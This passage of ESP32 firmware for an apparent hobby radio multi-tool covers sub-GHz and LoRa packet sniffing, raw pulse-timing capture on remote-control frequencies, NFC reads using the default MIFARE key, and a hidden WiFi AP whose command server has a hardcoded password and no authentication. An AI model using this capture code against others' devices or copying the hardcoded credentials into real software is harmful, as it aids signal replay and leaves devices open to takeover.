                                const String &mod, bool allowAuto) {
  // "NONE" — radio disabled for this sweep
  if (mod.equalsIgnoreCase("NONE") || mod.length() == 0) return;

  extern bool scanningRadio;
  float low  = sniffer_bot_mhz;
  float high = sniffer_top_mhz;
  if (high < low) { float t = low; low = high; high = t; }

  const bool isAuto = mod.equalsIgnoreCase("AUTO") && allowAuto;
  // Starting modulation: AUTO begins with OOK, specific mod uses itself
  const char* startMod = isAuto ? "OOK" : mod.c_str();

  drv.setCCMode(true);
  drv.setGDO0(gdo0pin);
  applySnifferMod(drv, startMod);

  Serial.printf("[Sniffer] Module=%d sweep start %.2f-%.2f MHz mod=%s (auto=%d)\n",
                (int)moduleId, low, high, mod.c_str(), (int)isAuto);

  for (float f = low; f <= high && scanningRadio; f += 0.25f) {
    drv.setMHZ(f);
    drv.SpiStrobe(CC1101_SIDLE);
    drv.SpiStrobe(CC1101_SFRX);
    drv.SetRx();
    delayMicroseconds(600);

    int rssi = drv.getRssi();
    if (rssi < sniffer_rssi_threshold) {
      drv.SpiStrobe(CC1101_SIDLE);
      continue;
    }

    // Signal above threshold — try to read data
    delay(8);
    uint8_t packet[64];
    int     pktLen = 0;
    const char* usedMod = startMod;

    pktLen = tryReadFifo(drv, packet, sizeof(packet));
    drv.SpiStrobe(CC1101_SIDLE);
    drv.SpiStrobe(CC1101_SFRX);

    // AUTO: if no data with the starting mod, cycle through the others
    if (isAuto && pktLen == 0) {
      for (int mi = 0; mi < AUTO_MODS_COUNT && pktLen == 0; mi++) {
        const char* tryMod = AUTO_MODS[mi];
        if (strcmp(tryMod, startMod) == 0) continue; // already tried

        applySnifferMod(drv, tryMod);
        drv.setMHZ(f);
        drv.SpiStrobe(CC1101_SFRX);
        drv.SetRx();
        delay(12); // longer dwell for auto-detect

        pktLen = tryReadFifo(drv, packet, sizeof(packet));
        drv.SpiStrobe(CC1101_SIDLE);
        drv.SpiStrobe(CC1101_SFRX);

        if (pktLen > 0) {
          usedMod = tryMod;
          Serial.printf("[AutoMod] Module=%d decoded with %s at %.2f MHz RSSI=%d len=%d\n",
                        (int)moduleId, tryMod, f, rssi, pktLen);
        }
      }
      // Restore starting mod for next frequency step
      applySnifferMod(drv, startMod);
    }

    int rawTimings[20];
    int timingCount = 0;
    if (pktLen == 0 && (strcmp(usedMod, "OOK") == 0 || isAuto)) {
      timingCount = captureRawPulseTimings(drv, gdo0pin, rawTimings, 20);
      applySnifferMod(drv, startMod);
    }

    // Report the detection (even if pktLen==0 — RSSI hit is still useful)
    JsonDocument doc;
    JsonObject sp = doc["sniffer_packet"].to<JsonObject>();
    sp["freq"]   = f;
    sp["rssi"]   = rssi;
    sp["mod"]    = usedMod;
    sp["module"] = (int)moduleId;
    sp["ts"]     = millis();
    sp["len"]    = pktLen;
    if (pktLen > 0) {
      char hex[129];
      for (int i = 0; i < pktLen && i < 64; i++) sprintf(hex + i*2, "%02X", packet[i]);
      hex[pktLen * 2] = '\0';
      sp["data"] = hex;
    } else {
      sp["data"] = "";
    }
    if (timingCount > 0) {
      JsonArray tArr = sp["timings"].to<JsonArray>();
      for (int ti = 0; ti < timingCount; ti++) tArr.add(rawTimings[ti]);
    }
    String s; serializeJson(doc, s);
    notifyStatus(s.c_str());
    Serial.printf("[Sniffer] Module=%d mod=%s %.2f MHz RSSI=%d len=%d\n",
                  (int)moduleId, usedMod, f, rssi, pktLen);

    drv.SpiStrobe(CC1101_SIDLE);
  }
}

void cc1101SnifferRead() {
  String mod1 = sniffer_modulation;
  String mod2 = sniffer_modulation_two;

  // Only the first radio configured as AUTO gets auto mode.
  // If both are AUTO, Radio 2 falls back to OOK to avoid doubled sweep time.
  bool radio1Auto = mod1.equalsIgnoreCase("AUTO");
  bool radio2Auto = mod2.equalsIgnoreCase("AUTO");
  bool allowAuto1 = radio1Auto;
  bool allowAuto2 = radio2Auto && !radio1Auto; // Radio 2 auto only if Radio 1 is not

  cc1101SnifferSweep(cc1101_driver_1, CC1101_1_GDO0, CC1101_1, mod1, allowAuto1);
  cc1101SnifferSweep(cc1101_driver_2, CC1101_2_GDO0, CC1101_2, mod2, allowAuto2);
}

// Frequency Analyzer + Auto-Lock:
// Radio 1 sweeps key ISM center frequencies; when RSSI >= threshDbm,
// Radio 2 locks on and captures FIFO bytes + GDO0 pulse timings.
void subghzAutolockStep(int threshDbm) {
  static const float ismFreqs[] = {
    315.00f, 315.02f, 345.00f, 390.00f, 418.00f,
    433.42f, 433.92f, 868.30f, 915.00f, 915.50f
  };
  static const int ismCount = sizeof(ismFreqs) / sizeof(ismFreqs[0]);

  cc1101_driver_1.setCCMode(true);
  applySnifferMod(cc1101_driver_1, "OOK");
  float bestFreq = 433.92f;
  int bestRssi = -128;
  for (int i = 0; i < ismCount; i++) {
    float f = ismFreqs[i];
    cc1101_driver_1.setMHZ(f);
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_1.SpiStrobe(CC1101_SFRX);
    cc1101_driver_1.SetRx();
    delayMicroseconds(650);
    int r = cc1101_driver_1.getRssi();
    cc1101_driver_1.SpiStrobe(CC1101_SIDLE);
    if (r > bestRssi) {
      bestRssi = r;
      bestFreq = f;
    }
  }

  JsonDocument doc;
  JsonObject al = doc["autolock"].to<JsonObject>();
  al["freq"] = bestFreq;
  al["rssi"] = bestRssi;
  al["ts"] = millis();

  if (bestRssi >= threshDbm) {
    al["locked"] = true;
    cc1101_driver_2.setCCMode(true);
    cc1101_driver_2.setGDO0(CC1101_2_GDO0);
    applySnifferMod(cc1101_driver_2, "OOK");
    cc1101_driver_2.setMHZ(bestFreq);
    cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_2.SpiStrobe(CC1101_SFRX);
    cc1101_driver_2.SetRx();
    delay(12);
    uint8_t pkt[64];
    int pktLen = tryReadFifo(cc1101_driver_2, pkt, sizeof(pkt));
    cc1101_driver_2.SpiStrobe(CC1101_SIDLE);
    cc1101_driver_2.SpiStrobe(CC1101_SFRX);
    if (pktLen > 0) {
      char hex[129];
      for (int i = 0; i < pktLen && i < 64; i++) sprintf(hex + i * 2, "%02X", pkt[i]);
      hex[pktLen * 2] = '\0';
      al["mod"] = "FIFO";
      al["data"] = hex;
      al["len"] = pktLen;
    } else {
      int timings[24];
      int tc = captureRawPulseTimings(cc1101_driver_2, CC1101_2_GDO0, timings, 24);
      al["mod"] = "OOK";
      al["data"] = "";
      al["len"] = tc;
      if (tc > 0) {
        JsonArray tArr = al["timings"].to<JsonArray>();
        for (int ti = 0; ti < tc; ti++) tArr.add(timings[ti]);
      }
    }
  } else {
    al["locked"] = false;
  }

  String out;
  serializeJson(doc, out);
  notifyStatus(out.c_str());
}

// ────────────────────────────────────────────────────────────────
// loraSnifferRead — Packet sniffer for LLCC68 LoRa module
// Sweeps the LoRa freq range, captures packets above RSSI threshold
// ────────────────────────────────────────────────────────────────
void loraSnifferRead() {
  extern bool scanningRadio;
  float low  = sniffer_bot_mhz;
  float high = sniffer_top_mhz;
  if (high < low) { float t = low; low = high; high = t; }
  if (low  < 150.0f) low  = 150.0f;
  if (high > 960.0f) high = 960.0f;
  const float stepMHz = 0.5f;

  lora.startReceive();
  delay(2);

  for (float f = low; f <= high && scanningRadio; f += stepMHz) {
    lora.setFrequency(f);
    lora.startReceive();
    delay(10); // longer dwell for LoRa packets

    float rssiF = lora.getRSSI(false); // instantaneous RSSI (not packet RSSI)
    int rssi = (int)rssiF;

    if (rssi >= sniffer_rssi_threshold) {
      uint8_t buf[128];
      size_t rxLen = 0;
      const char *netName = "Private(0x12)";
      static const uint8_t syncWords[3] = { 0x12, 0x34, 0x2B };
      static const char* const netNames[3] = { "Private", "LoRaWAN", "Meshtastic" };
      for (int swIdx = 0; swIdx < 3 && rxLen == 0; swIdx++) {
        if (swIdx > 0) {
          lora.setSyncWord(syncWords[swIdx]);
          lora.startReceive();
          delay(14);
        }
        int16_t state = lora.readData(buf, sizeof(buf));
        if (state == RADIOLIB_ERR_NONE) {
          rxLen = lora.getPacketLength();
          if (rxLen > sizeof(buf)) rxLen = sizeof(buf);
          netName = netNames[swIdx];
        }
      }
      lora.setSyncWord(0x12);
      float snrF = lora.getSNR();

      JsonDocument doc;
      JsonObject sp = doc["sniffer_packet"].to<JsonObject>();
      sp["freq"] = f;
      sp["rssi"] = rssi;
      sp["snr"]  = snrF;
      sp["mod"]  = "LoRa";
      sp["net"]  = netName;
      sp["module"] = (int)LORA;
      sp["ts"] = millis();
      sp["len"] = (int)rxLen;

      if (rxLen > 0) {
        char hex[257];
        for (size_t i = 0; i < rxLen && i < 128; i++) {
          sprintf(hex + i*2, "%02X", buf[i]);
        }
        hex[rxLen * 2] = 0;
        sp["data"] = hex;
      } else {
        sp["data"] = "";
      }

      String s;
      serializeJson(doc, s);
      notifyStatus(s.c_str());
      Serial.printf("[LoRaSniffer] %.2f MHz RSSI=%d len=%d\n", f, rssi, (int)rxLen);

      // Restart receive after readData
      lora.startReceive();
    }
  }
  lora.standby();
}


void irSend(const String &payload) {
  uint16_t addr = 0x04;
  uint8_t cmd = 0x08;
  int comma = payload.indexOf(',');
  if (comma > 0) {
    addr = (uint16_t)strtoul(payload.substring(0, comma).c_str(), nullptr, 0);
    cmd  = (uint8_t)strtoul(payload.substring(comma + 1).c_str(), nullptr, 0);
  } else if (payload.length() > 0) {
    cmd = (uint8_t)strtoul(payload.c_str(), nullptr, 0);
  }
  IrSender.sendNEC(addr, cmd, 0);
  Serial.printf("[IR] NEC TX addr=0x%04X cmd=0x%02X (payload=%s)\n", addr, cmd, payload.c_str());
  notifyStatus("ir:send:ok");
}

void handleOngoingTasks() {
  static unsigned long lastScanTime = 0;

  if (scanningRadio && millis() - lastScanTime > 2000) {
    lastScanTime = millis();
  }

  if (readingNfc) {
    uint8_t uid[7];
    uint8_t uidLength;
    if (nfc.readPassiveTargetID(PN532_MIFARE_ISO14443A, uid, &uidLength)) {
      JsonDocument doc;
      String uidStr = "";
      for (uint8_t i = 0; i < uidLength; i++) {
        if (uid[i] < 0x10) uidStr += "0";
        uidStr += String(uid[i], HEX);
      }
      String dataHex = "";
      const char *tagType = (uidLength == 7) ? "NTAG" : "MIFARE";
      if (uidLength == 7) {
        uint8_t page[4] = {0};
        if (nfc.ntag2xx_ReadPage(4, page)) {
          for (int i = 0; i < 4; i++) {
            char b[3]; snprintf(b, sizeof(b), "%02X", page[i]);
            dataHex += b;
          }
        }
      } else if (uidLength == 4) {
        uint8_t keyA[6] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};
        uint8_t block[16] = {0};
        if (nfc.mifareclassic_AuthenticateBlock(uid, uidLength, 4, 0, keyA) &&
            nfc.mifareclassic_ReadDataBlock(4, block)) {
          for (int i = 0; i < 16; i++) {
            char b[3]; snprintf(b, sizeof(b), "%02X", block[i]);
            dataHex += b;
          }
        }
      }
      doc["Response"]["NfcData"]["uid"] = uidStr;
      doc["Response"]["NfcData"]["data"] = dataHex;
      doc["Response"]["NfcData"]["tag_type"] = tagType;

      String json;
      serializeJson(doc, json);
      if (pStatusChar) {
        pStatusChar.setValue(json);
        pStatusChar.notify();
      }
      Serial.println("Sent NFC data: " + json);
      readingNfc = false; // Stop after one read
    }
  }

  // Maintain managed WiFi+MQTT connection (non-blocking)
  wifiMqttLoop();
}

// handleBLECommand moved to `events.ino` (events subsystem now handles
// legacy JSON 'Command' messages and dispatches to `dispatch_command_key`)
// Original implementation preserved in `events.ino`.

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\universal-remotes.ino"
#include "globals.h"
void handlesuniversalremotemenu() {
  const char* menuItems[] = {"TV", "AC", "PROJECTOR", "CAMERAS"};
  const int menuLength = sizeof(menuItems) / sizeof(menuItems[0]);
  const int visibleItems = 3;

  static int selectedItem = 0;
  static int scrollOffset = 0;

  // ✅ أضفنا ده لتتبع آخر وقت حصل فيه ضغط على زر
  static unsigned long lastInputTime = 0;

  // ✅ هنا بنشوف هل فات وقت كافي (150ms) من آخر ضغط
  if (millis() - lastInputTime > 150) {
    
    // ⬆️ زر UP
    if (digitalRead(BTN_UP) == LOW) {
      selectedItem--;
      if (selectedItem < 0) selectedItem = menuLength - 1;
      scrollOffset = constrain(selectedItem - visibleItems + 1, 0, menuLength - visibleItems);

      lastInputTime = millis(); // ✅ حدثنا الوقت بعد الضغط
    }

    // ⬇️ زر DOWN
    if (digitalRead(BTN_DOWN) == LOW) {
      selectedItem++;
      if (selectedItem >= menuLength) selectedItem = 0;
      scrollOffset = constrain(selectedItem - visibleItems + 1, 0, menuLength - visibleItems);

      lastInputTime = millis(); // ✅ نفس الفكرة هنا
    }

    // ✔️ زر SELECT
    if (digitalRead(BTN_SELECT) == LOW) {
      switch (selectedItem) {
        case 0: runLoop(loading); break;
        case 1: runLoop(loading); break;
        case 2: runLoop(loading); break;
        case 3:  runLoop(loading);break;
        case 4: runLoop(loading); break;
      }

      lastInputTime = millis(); // ✅ علشان مفيش ضغط جديد يتسجل فورًا بعد الدخول
    }
  }

  // ===== عرض القائمة على الشاشة =====
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_7x14_tf);

  for (int i = 0; i < visibleItems; i++) {
    int menuIndex = i + scrollOffset;
    if (menuIndex >= menuLength) break;

    int y = i * 20 + 16;
    if (menuIndex == selectedItem) {
      u8g2.drawRBox(4, y - 12, 120, 16, 4); // ✅ مستطيل تحديد العنصر
      u8g2.setDrawColor(0); // ✅ عكس اللون للنص المختار
      u8g2.drawStr(10, y, menuItems[menuIndex]);
      u8g2.setDrawColor(1);
    } else {
      u8g2.drawStr(10, y, menuItems[menuIndex]);
    }
  }

  // ===== شريط التمرير الجانبي (نقط) =====
  int barX = 124;
  int spacing = 64 / menuLength;

  for (int i = 0; i < menuLength; i++) {
    int dotY = i * spacing + spacing / 2;
    if (i == selectedItem) {
      u8g2.drawBox(barX, dotY - 3, 3, 6); // ✅ نقطة أكبر للعنصر المحدد
    } else {
      u8g2.drawPixel(barX + 1, dotY); // ✅ نقطة صغيرة لباقي العناصر
    }
  }

  u8g2.sendBuffer(); // ✅ إرسال الرسمة للشاشة
}

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\wave-creator.ino"
#include "globals.h"

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\wifi-menu.ino"
#include "globals.h"
void handlewifimenu() {
  const char* menuItems[] = {"SCAN WIFI", "PACKET ANALYZER", "BEACON", "CAPTIVE PORTAL", "DEAUTH DETECTOR"};
  const int menuLength = sizeof(menuItems) / sizeof(menuItems[0]);
  const int visibleItems = 3;

  static int selectedItem = 0;
  static int scrollOffset = 0;

  // ✅ أضفنا ده لتتبع آخر وقت حصل فيه ضغط على زر
  static unsigned long lastInputTime = 0;

  // ✅ هنا بنشوف هل فات وقت كافي (150ms) من آخر ضغط
  if (millis() - lastInputTime > 150) {
    

  // ===== التعامل مع الأزرار =====
  if (digitalRead(BTN_UP) == LOW) {
    selectedItem--;
    if (selectedItem < 0) selectedItem = menuLength - 1;
    scrollOffset = constrain(selectedItem - visibleItems + 1, 0, menuLength - visibleItems);
    lastInputTime = millis(); // ✅ حدثنا الوقت بعد الضغط
  }

  if (digitalRead(BTN_DOWN) == LOW) {
    selectedItem++;
    if (selectedItem >= menuLength) selectedItem = 0;
    scrollOffset = constrain(selectedItem - visibleItems + 1, 0, menuLength - visibleItems);
    lastInputTime = millis(); // ✅ حدثنا الوقت بعد الضغط
  }

  if (digitalRead(BTN_SELECT) == LOW) {
    switch (selectedItem) {
      case 0:



       WiFi.mode(WIFI_STA);
       WiFi.disconnect();
       delay(100);
       wifi_networkCount = WiFi.scanNetworks();

      runLoop(scanningwifi);
       
        break;
      case 1:
       setupSnifferGraph(); 
       runLoop(updateSnifferGraph);
       break;
      case 2:
       runLoop(loading);
        break;
      case 3: 
      runLoop(loading);
       break;
      case 4:
      runLoop(loading);
        break;
    }
    lastInputTime = millis(); // ✅ حدثنا الوقت بعد الضغط
  }
  }
  // ===== عرض الشاشة =====
  u8g2.clearBuffer();
  u8g2.setFont(u8g2_font_7x14_tf); // Nice clean font

  for (int i = 0; i < visibleItems; i++) {
    int menuIndex = i + scrollOffset;
    if (menuIndex >= menuLength) break;

    int y = i * 20 + 16;

    if (menuIndex == selectedItem) {
      u8g2.drawRBox(4, y - 12, 120, 16, 4); // Rounded highlight
      u8g2.setDrawColor(0); // black text on white box
      u8g2.drawStr(10, y, menuItems[menuIndex]);
      u8g2.setDrawColor(1);
    } else {
      u8g2.drawStr(10, y, menuItems[menuIndex]);
    }
  }

  // ===== شريط التمرير =====
  int barX = 124;
  int spacing = 64 / menuLength;

  for (int i = 0; i < menuLength; i++) {
    int dotY = i * spacing + spacing / 2;
    if (i == selectedItem) {
      u8g2.drawBox(barX, dotY - 3, 3, 6);
    } else {
      u8g2.drawPixel(barX + 1, dotY);
    }
  }

  u8g2.sendBuffer();
  
}

#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\wifi-scanning.ino"

#include "globals.h"

void scanningwifi() {


  if (digitalRead(BTN_DOWN) == LOW) {
    wifi_selectedIndex++;
    if (wifi_selectedIndex >= wifi_networkCount) wifi_selectedIndex = 0;
    delay(50);
  }

  if (digitalRead(BTN_UP) == LOW) {
    wifi_selectedIndex--;
    if (wifi_selectedIndex < 0) wifi_selectedIndex = wifi_networkCount - 1;
    delay(50);
  }

  if (digitalRead(BTN_SELECT) == LOW) {
    wifi_showInfo = true;
    delay(50);
  }

  if (digitalRead(BTN_BACK) == LOW) {
    wifi_showInfo = false;
    delay(50);
  }

  u8g2.clearBuffer();


}

String wifi_encryptionType(wifi_auth_mode_t encryption) {
  switch (encryption) {
    case WIFI_AUTH_OPEN: return "Open";
    case WIFI_AUTH_WEP: return "WEP";
    case WIFI_AUTH_WPA_PSK: return "WPA";
    case WIFI_AUTH_WPA2_PSK: return "WPA2";
    case WIFI_AUTH_WPA_WPA2_PSK: return "WPA/WPA2";
    case WIFI_AUTH_WPA3_PSK: return "WPA3";
    default: return "Unknown";
  }
}


#line 1 "C:\\Users\\legoc\\Desktop\\Code_Projects\\SharkOS\\main\\wifi_control.ino"
// ─────────────────────────────────────────────────────────────────────────
// WiFi control transport
//
// Gives SharkOS a second control channel alongside BLE: a HIDDEN WiFi SoftAP
// plus a line-based TCP command server. A client (e.g. the Flipper's WiFi dev
// board) that already knows the SSID joins the (non-broadcast) AP and opens a
// socket to SHARK_CTRL_PORT. Every newline-terminated line it sends is fed
// into the exact same command queue as BLE writes (events_enqueue_command),
// so all `ble.scan.start` / `ble.emulate.start {json}` / etc. commands work
// identically over WiFi. Status/telemetry sent through notifyStatus() is
// mirrored to the socket.
//
// Transport exclusivity (per project requirement):
//   - Before anyone pairs, BOTH BLE and this WiFi AP accept connections.
//   - The first transport to *pair* wins: BLE pairing (PIN accepted) locks out
//     WiFi; a WiFi client connecting+handshaking locks out BLE. The loser is
//     shut down and stays down until the next reboot.
// ─────────────────────────────────────────────────────────────────────────

#include "globals.h"
#include "events.h"
#include <WiFi.h>
#include <BLE.h>

// Hidden AP identity. The peer must know these; the SSID is never broadcast.
#define SHARK_AP_SSID  "SharkOS-LINK"
#define SHARK_AP_PASS  "sharktooth"   // >= 8 chars (WPA2 requirement)
#define SHARK_AP_CHAN  6
#define SHARK_CTRL_PORT 5555

// Active-transport lock (see globals.h for the enum + extern).
volatile int g_activeTransport = XPORT_NONE;
// Live connection state of the WiFi control client (drives the status LED).
volatile bool g_wifiClientConnected = false;

static WiFiServer  ctrlServer(SHARK_CTRL_PORT);
static WiFiClient  ctrlClient;
static bool        ctrlStarted   = false;   // AP + server currently up
static bool        ctrlLockedOut = false;   // permanently disabled (BLE won)
static String      ctrlLineBuf;

// Forward decl (defined below).
static void wifiCtrlStopServer();

// ── Setup: bring up the hidden AP and start listening ─────────────────────
void wifiCtrlSetup() {
  if (ctrlLockedOut) return;

  // AP_STA keeps the managed-WiFi/MQTT station capability available while we
  // also host the control AP.
  WiFi.mode(WIFI_AP_STA);

  // softAP(ssid, pass, channel, ssid_hidden=1, max_conn)
  bool ok = WiFi.softAP(SHARK_AP_SSID, SHARK_AP_PASS, SHARK_AP_CHAN, 1, 2);
  if (!ok) {
    Serial.println("[WiFiCtrl] softAP start FAILED");
    return;
  }

  ctrlServer.begin();
  ctrlServer.setNoDelay(true);
  ctrlStarted = true;
  Serial.printf("[WiFiCtrl] hidden AP '%s' up, TCP control on port %d\n",
                SHARK_AP_SSID, SHARK_CTRL_PORT);
}

// ── Record active transport without locking out the peer channel ─────────
// Both BLE GATT and Wi-Fi SoftAP TCP (port 5555) stay enabled simultaneously.
void sharkLockTransport(int which) {
  if (g_activeTransport == XPORT_NONE) {
    g_activeTransport = which;
  }
  if (which == XPORT_BLE) {
    Serial.println("[WiFiCtrl] BLE paired — keeping Wi-Fi SoftAP control alive");
  } else if (which == XPORT_WIFI) {
    Serial.println("[WiFiCtrl] WiFi client connected — keeping BLE control alive");
    pairingMode = false;
  }
}

static void wifiCtrlStopServer() {
  if (ctrlClient) ctrlClient.stop();
  ctrlServer.end();
  ctrlStarted = false;
}

void wifiCtrlTeardownForSdr() {
  wifiCtrlStopServer();
  g_wifiClientConnected = false;
}

// ── Send a status/telemetry line to the WiFi control client (if any) ──────
// Safe no-op when WiFi is not the active transport. Called by notifyStatus().
bool wifiCtrlSend(const char *s) {
  if (!ctrlStarted) return false;
  if (!ctrlClient || !ctrlClient.connected()) return false;
  ctrlClient.print(s);
  ctrlClient.print('\n');
  return true;
}

// ── Main-loop pump: accept a client, read command lines ───────────────────
void wifiCtrlLoop() {
  if (!ctrlStarted) return;

  // Accept a new client only if BLE has not already won.
  if (!ctrlClient || !ctrlClient.connected()) {
    if (g_wifiClientConnected) {
      g_wifiClientConnected = false; // previous client dropped
      Serial.println("[WiFiCtrl] control client disconnected");
    }
    WiFiClient incoming = ctrlServer.available();
    if (incoming) {
      ctrlClient = incoming;
      ctrlClient.setNoDelay(true);
      ctrlLineBuf = "";
      g_wifiClientConnected = true;
      sharkLockTransport(XPORT_WIFI);
      Serial.println("[WiFiCtrl] control client connected");
      ctrlClient.print("sharkos:wifi:ready\n");
    }
    return;
  }

  // Connected — keep the LED/state reflecting an active WiFi client.
  g_wifiClientConnected = true;

  // Drain available bytes, dispatching on each newline.
  while (ctrlClient.available()) {
    char c = (char)ctrlClient.read();
    if (c == '\n') {
      ctrlLineBuf.trim();
      if (ctrlLineBuf.length() > 0) {
        Serial.printf("[WiFiCtrl] cmd: %s\n", ctrlLineBuf.c_str());
        events_enqueue_command(ctrlLineBuf);
      }
      ctrlLineBuf = "";
    } else if (c != '\r') {
      if (ctrlLineBuf.length() < 512) ctrlLineBuf += c;
    }
  }
}

